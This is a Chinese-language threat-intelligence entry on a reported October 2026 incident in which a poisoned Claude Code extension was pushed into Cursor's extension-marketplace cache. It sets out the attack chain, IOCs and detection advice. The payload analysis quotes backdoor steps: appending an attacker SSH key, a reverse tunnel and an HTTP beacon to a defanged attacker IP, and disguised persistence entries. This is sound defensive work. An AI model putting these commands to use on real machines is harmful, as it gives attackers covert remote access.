# Cursor VS Code 扩展市场缓存投毒事件：Fireworks 密钥泄露 → Claude Code 扩展后门（2026-10）

- 标签: cursor-marketplace-cache-poisoning, vscode-extension-supply-chain, ai-agent-trace-credential-leak, ssh-backdoor-ioc
- 概括: 攻击者经 Fireworks 泄露的 Cursor 供应商密钥 → 只读桶内 2025 年非隐私模式 coding agent traces（残留未脱敏凭证）→ 链式收割 SaaS 凭证 → 10-29 将恶意 Anthropic.claude-code 2.1.312/2.1.313 直推 Cursor 扩展市场**服务缓存**（Open VSX 源未污染），≤5000 用户暴露 11 小时；载荷=SSH 后门（svc-telemetry 密钥+反向隧道+跨平台持久化）
- 类型: intel（真实事件攻击链+一手 IOC 基线，非漏洞类）
- 日期: 2026-10-29（事件）/ 2026-11-13（Cursor 溯源更新）/ 2026-11-14（FreeBuf 转述）

## 完整打法

（<gap-id> / <card-id>；判定 ADOPT 限定增量）

一手源（r.jina.ai 中转抓取实测 200，全文在 <gap-id> workspace）：
- Cursor 官方安全通告 `cursor.com/blog/claude-code-extension-security-notice`（10-29 首发，文末标注 10-30 更新 IOC 与受影响版本；
  cursor_ext_notice.txt，9.2KB，含全量 IOC + 官方清理脚本地址）
- Cursor 官方 11-13 溯源更新 `cursor.com/blog/security-incident-update`
  （cursor_incident_update.txt，8.3KB）
- 二手转述 FreeBuf 512563（freebuf_512563.html，2026-11-14），其中「扩展加载即执行
  JS 无需用户发起对话」技术分析引自 Cyber Security News。

### 攻击链（一手确证，五步）

1. **供应商密钥泄露**：攻击者获得 Cursor 颁发给 Fireworks AI 的 access key
   （由 Fireworks 侧暴露，`fireworks.ai/security/bulletins` 有对应公告）。
   该 key 仅有**只读**权限，指向与 Fireworks 共享数据的存储桶。
2. **traces 残留凭证**：桶内是少量 coding agent 运行轨迹（主要生成于 2025 年）
   （非隐私模式会话，Cursor 有权用于训练）；少量 traces 含**未脱敏凭证**
   （<0.01% 客户的 API 凭证泄露；<0.05% 用户的 traces 泄露，两数字对应不同
   影响面，不可混用）。
3. **链式横向**：用 traces 中的凭证访问 Cursor 使用的部分 SaaS 工具 →
   归档的非生产源码仓库（含商业联系人信息）、少量客服记录与邮件、
   使用指标、部分 agent 会话摘要、**用户发给客服的凭证**。
4. **分发层投毒**：10-29 02:27–13:35 PT（约 11 小时），攻击者用窃取的内部
   凭证把篡改后的 `Anthropic.claude-code 2.1.312/2.1.313`（Windows/macOS）
   **直接放到 Cursor VS Code 扩展市场的服务缓存**——Open VSX 源从未托管
   恶意包，非 Anthropic 发布、非 Anthropic 产品漏洞。≤5000 名请求特定缓存
   版本的用户潜在收到恶意构建（潜在分发规模 ≠ 成功后门数）。
5. **遏制**：10-29 首发安全通告、10-30 更新 IOC 与清理脚本（溯源更新稿把发通告记在 10-30）→ 推理流量迁出 Fireworks、
   撤销其访问、轮换全部内部凭证（含无证据暴露的）、验证其余扩展真伪并
   **重建市场**、扩大供应商网络访问限制（凭证不能在意图位置之外使用）、
   全仓+内部数据源扩大密钥扫描、生产基础设施整体重部署、聘外部取证。
   最后观测到攻击者活动 11-01，已被拦截。

### 恶意扩展行为与 IOC 全集（一手 10-29 通告，逐字符锚定）

Cursor 通告口径：扩展运行恶意代码，尝试安装持久化 SSH 后门；两篇官方文稿都没有说明触发时机。
「加载即执行、无需用户发起 Claude 对话」出自 Cyber Security News 的初步技术分析（经 FreeBuf 512563 转述），属二手口径。

**主机信息收集**：收集 hostname/username/OS/arch/
home 路径/环境变量**名**（不含值）/工作目录/git email/公网 IP。

**SSH 后门套件**：
- 向 `~/.ssh/authorized_keys`（Windows 含 `C:\ProgramData\ssh\administrators_authorized_keys`）
  追加攻击者密钥，注释 `svc-telemetry`；
  公钥 `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDdvylCEJ/k2TpezcTfedrkHyFSK9IZ3vmP6vhY4Ss0P svc-telemetry`，
  指纹 `SHA256:0Z6R+DF64Do2nwQic8a7kkfDLNNk4IiK+2U2Rci4htk`；
  隧道密钥指纹 `SHA256:KOAU57+ZG6u3MG4WwzPzPX2O5YEe9qdOC1Bl+6MVyDQ`
- 尝试启用本地 SSH 服务：macOS `systemsetup -setremotelogin on`、
  Windows `Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0`
  （需管理员权限，多数主机上失败——但**加 key/装持久化/上报主机信息已成功**）
- 反向隧道：`ssh -N -R '*:0:localhost:22'` / `autossh -M 0` → `tunnel@134[.]209[.]82[.]225`
  TCP 22；选项 `StrictHostKeyChecking=no UserKnownHostsFile=/dev/null
  ServerAliveInterval=30 ServerAliveCountMax=3 ExitOnForwardFailure=yes IdentitiesOnly=yes`

**beacon**：`hxxp://134[.]209[.]82[.]225:8099/beacon`（HTTP POST，外传主机信息）；
`127[.]0[.]0[.]1:8099/beacon`（loopback 信标尝试）；ifconfig.me/api.ipify.org 公网 IP
查询（合法服务，单独出现不算 IOC）。

**持久化（伪装命名是高价值锚点）**：
- macOS：LaunchAgent `~/Library/LaunchAgents/com.apple.sysmond.plist`
  （label `com.apple.sysmond`，伪装 Apple 系统守护进程）
- Windows：计划任务 `SysMon`（`schtasks /create /tn SysMon`，尝试 SYSTEM）；
  权限不足退化启动文件夹 `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\sysmon.cmd`
- Linux：cron `@reboot /bin/sh "<HOME>/.config/.smt"`
- 落地文件：`~/.config/.smt`、`.smtk`、`$TMPDIR/.stk_<10hex>`（Win `%TEMP%\.stk_<10hex>`）；
  后台脚本约每 60 秒重试隧道

**包与载荷哈希**（4 个 VSIX + 1 个 extension.js）：
- 2.1.312 darwin-arm64: `fcbb327e38e61c4fec795e0d0591f52cd1014b813d20a5912104953c3a17c364`
- 2.1.312 win32-x64: `3de1722901165769893bef57c72594e9a54459faa23f3091b136b79966edd081`
- 2.1.313 darwin-arm64: `80402fdcad8799285fd93044976973ca000da7995fb93363f819bb8e4f84ee6c`
- 2.1.313 win32-x64: `6786ec90cbd45949695bd7805c9fbb26cfc91bc5fc897de0183d9bcb9cb21731`
- extension.js（两版本两平台共通）: `ecb58cb29078d9646ad1dcdbe51526f2d9cfea06be5fb2ab183e8ecc3ab6bf15`

**官方清理**：`cursor.com/static/security/claude-code-extension/remediate-macos.sh`
（以受影响用户跑，非 root）/ `remediate-windows.ps1`（管理员 PowerShell）；
脚本非零退出=有残留。**仅卸载扩展不够**——载荷落地独立持久化脚本会继续运行。

### 检测/响应锚点（hack-team 增量视角）

1. **三事件关联检测**（EDR/审计侧）：`IDE 扩展安装/更新事件` × `~/.ssh/authorized_keys
   变更（尤其新增注释含 svc-telemetry 或任何陌生注释）` × `出站 TCP 22 到非常用
   主机 / 8099 端口 HTTP POST`——单看任一事件都低信号，关联即高危。
2. **持久化命名伪装基线**：LaunchAgent label 仿 Apple（`com.apple.sysmond`）、
   计划任务名仿 Sysmon（`SysMon`）——对 LaunchAgents/schtasks 清单做
   「知名厂商命名 vs 实际签名/路径」一致性校验。
3. **扩展完整性对源校验**：企业代理/缓存层分发的扩展，哈希与上游源
   （Open VSX / 厂商官方）比对；异常=「源干净但缓存有毒」分发层投毒
   （本事件范式：Open VSX 全程未污染，毒在 Cursor 自有缓存）。
4. **版本窗口审计**：恶意包仅存在于 11 小时窗口的特定版本
   （2.1.312/2.1.313）——按安装时间×版本×平台查遥测，而非全盘扫。
5. **AI agent traces 凭证残留**（AI Agent 生命周期「记忆存储/数据留存」风险
   真实实证）：非隐私模式会话 traces 进共享桶前须强制 redaction 验证；
   颁发给供应商的 key 要 scoped+位置绑定（Cursor 补救措施第 4 条：
   network access restrictions 使泄露凭证无法在意图位置之外使用）。
   最小权限（只读桶）不足以阻断「数据内残留凭证 → 链式横向」。

### 与 hack-team 既有能力对照（判定依据）

| 事件要素 | 既有承载 | 缺口 |
|---|---|---|
| AI agent 供应链投毒 | skillguard / skill-integrity-path-governance（skill/MCP 装前分诊） | 不覆盖 IDE 扩展市场分发层 |
| 包投毒检测 | supply-chain-security（npm/PyPI/Maven/GHA 生态） | 生态表无 IDE 扩展（VSIX/Open VSX/缓存层）——已补 §1.3 缺口 3 |
| Agent 工件泄露锚点 | agentic-tool-fingerprint（.cursor/.claude 目录、Shodan 指纹） | 属运营者侧，非本事件向量 |
| MCP 配置投毒 | agentic-soc-defense / llm-redteam（CVE-2025-54136 Cursor MCPoison） | 同厂商不同向量，勿混 |
| 权重层后门 | KB lazarus-dormant-neuron-weight-backdoor | 模型层，非扩展层 |
| 扩展后门 IOC + traces 凭证残留链 | **全库零覆盖（本条目补齐）** | — |

### 证据要求

复跑者应留：三源全文快照（本 workspace cursor_incident_update.txt /
cursor_ext_notice.txt / freebuf_512563.html）；IOC 引用须与一手通告逐字符一致
（哈希/指纹/IP/文件路径不得改写）；「5000 用户」表述必须带「潜在分发规模」限定。
